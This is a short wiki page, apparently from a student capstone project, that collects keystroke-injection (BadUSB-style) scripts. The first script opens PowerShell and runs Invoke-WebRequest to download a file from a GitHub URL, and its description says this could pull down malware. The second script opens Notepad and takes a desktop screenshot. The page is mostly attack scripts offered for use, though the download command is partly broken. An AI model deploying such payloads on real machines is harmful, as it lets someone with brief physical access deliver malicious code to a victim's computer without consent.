# Attack code page
<details>

<summary>Opening powerhshell and getting a web request</summary>

Created 12/3/25. 

**Summary**: Works by opening powershell and then getting a web request. Doesn't fully work due to needing permissions for the request, could be used to pull down malware or other services from our wiki.

```
REM Example Modifier Key Combo Keystroke Injection for Windows
ATTACKMODE HID STORAGE
DELAY 250
WINDOWS-r
DELAY 500
STRING powershell.exe
DELAY 500
ENTER
DELAY 500
STRING 
DELAY 1000
STRING Invoke-WebRequest -Uri https://github.com/GavinFrancisco/Capstone-Wiki---CCC-410/blob/main/testing -Outfile = C:\Users\
DELAY 500
ENTER
```

</details>

<details>

<summary>Taking a screenshot</summary>

**Summary**: This works by opening notepad, saying enjoy this screenshot before taking a snapshot of the current desktop. Then closes notepad.

```
REM taking a screenshot
DELAY 3000
WINDOWS r
DELAY 1000
STRING notepad
ENTER
DELAY 1000
STRING enjoy this screenshot!
DELAY 1000
WINDOWS PRINTSCREEN
DELAY 3000
ENTER
DELAY 1000
ALT F4
```

</details>
